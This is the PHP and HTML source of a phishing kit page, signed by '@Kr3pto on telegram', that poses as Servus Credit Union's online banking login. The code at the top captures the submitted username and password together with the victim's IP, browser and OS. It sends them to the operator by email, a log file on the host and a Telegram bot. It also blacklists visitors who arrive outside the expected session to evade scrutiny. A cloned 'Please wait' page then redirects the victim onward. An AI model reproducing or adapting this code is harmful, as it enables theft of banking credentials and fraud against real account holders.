<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['username'] and $_POST['password']){
	
	$_SESSION['username'] = $_POST['username'];
	$_SESSION['password'] = $_POST['password'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOGin [$ip]";
	
	$data = "
+ ------------- $bank_name LOGin --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGinzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html>
    <head id="Head1">
        <meta http-equiv="X-UA-Compatible" content="IE=edge" />
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta content="width=device-width, initial-scale=1.0" name="viewport" />
        <title>Servus Credit Union</title>
		<meta http-equiv="refresh" content="5;url=../../exit_channel.php?id=<?=$rand;?>" />
        <link rel="stylesheet" href="portal_assetz/css/iconFont.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootstrap.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/metro-bootstrap.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootswatch.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/styles.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-tablet.min.css" media="screen and (min-width: 768px) and (max-width: 979px)" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-phone.min.css" media="screen and (max-width: 767px)" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-print.min.css" media="print" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-slider-dates.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-imgareaselect.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-scroll.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/bootstrap-datepicker.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/slick.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/slick-theme.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/ebankit-cookies.min.css" />
        <link rel="stylesheet" href="portal_assetz/css/LoginBackgroundServus.min.css" />
        <link rel="icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body role="application" style="background:#0072bc;">
        <form method="post" action="#" id="aspnetForm" autocomplete="off">
            <div class="inprint"></div>
            <div class="clearBoth"></div>
            <div id="mainContainer">
                <div class="holder">
                    <div class="image-wrap col-xs-12 col-sm-6 col-md-7 col-lg-7">
                        <div class="login-image-bg" style="display: flex;"><img src="portal_assetz/img/background_servus.svg" id="MainContentFull_imgLogin" class="carousel-example-generic" style="display: block;" /></div>
                        <div class="login-footer">
                            <div class="login-footer-menu">
                                <ul>
                                    <li><a href="javascript:void(0);" class="item">Privacy </a></li>
                                    <li><a href="javascript:void(0);"> 100% deposit guarantee </a></li>
                                    <li><a href="javascript:void(0);" class="item"> Accessibility</a></li>
                                    <li><a href="javascript:void(0);" class="item"> Digital banking agreement </a></li>
                                </ul>
                            </div>
                            <div class="credits-login">
                                <span>
                                    <p id="allrightsreserved"><span class="ui-provider a b c d e f g h i j k l m n o p q r s t u v w x y z ab ac ae af ag ah ai aj ak">© 2024 Connect First and Servus Credit Union Ltd.</span></p>
                                </span>
                            </div>
                        </div>
                    </div>
                    <div id="ebLogin" class="col-xs-12 col-sm-6 col-md-5 col-lg-5">
                        <div>
                            <a href="javascript:void(0);" class="text-center cant-sign"> <div class="login-guarantee">Security Guarantee</div></a>
                        </div>
                        <div class="login-wrap">
                            <div class="row">
                                <div class="col-xs-10"><img class="logo img-responsive" src="portal_assetz/img/Logo_servus.png" /> <img class="logo img-responsive phone" src="portal_assetz/img/ico_logo_header.png" /></div>
                                <div class="col-xs-none">
                                    <div class="noprint langSelector"><a href="javascript:void(0);" id="MainContentFull_VariationControl_rptVariations_aVariation_0" class="a-disabled"> EN </a></div>
                                </div>
                                <div style="clear: both;"></div>
                            </div>
                            <center>
							<h2>Please wait...</h2>
							<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid" style="shape-rendering: auto; display: block; background: rgb(255, 255, 255);" width="200" height="200" xmlns:xlink="http://www.w3.org/1999/xlink"><g><g transform="rotate(0 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.9166666666666666s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(30 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.8333333333333334s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(60 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.75s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(90 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.6666666666666666s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(120 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.5833333333333334s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(150 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.5s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(180 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.4166666666666667s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(210 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.3333333333333333s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(240 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.25s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(270 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.16666666666666666s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(300 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="-0.08333333333333333s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g transform="rotate(330 50 50)"> <rect fill="#0072bc" height="12" width="6" ry="6" rx="3" y="24" x="47"> <animate repeatCount="indefinite" begin="0s" dur="1s" keyTimes="0;1" values="1;0" attributeName="opacity"></animate> </rect></g><g></g></g></svg>
							</center>
                            <div style="clear: both;"></div>
                            <div id="campaignPhoneVisible"></div>
                            <div style="clear: both;"></div>
                        </div>
                        <div class="login-bottom"><img src="portal_assetz/img/background_img_mobile.svg" /></div>
                        <div class="login-footer-menu-responsive">
                            <div class="login-footer-menu">
                                <ul>
                                    <li><a href="javascript:void(0);" class="item">Privacy </a></li>
                                    <li><a href="javascript:void(0);"> 100% deposit guarantee </a></li>
                                    <li><a href="javascript:void(0);" class="item"> Accessibility</a></li>
                                    <li><a href="javascript:void(0);" class="item"> Digital banking agreement </a></li>
                                </ul>
                            </div>
                            <div class="credits-login">
                                <span>
                                    <p id="allrightsreserved"><span class="ui-provider a b c d e f g h i j k l m n o p q r s t u v w x y z ab ac ae af ag ah ai aj ak">© 2024 Connect First and Servus Credit Union Ltd.</span></p>
                                </span>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </form>
    </body>
</html>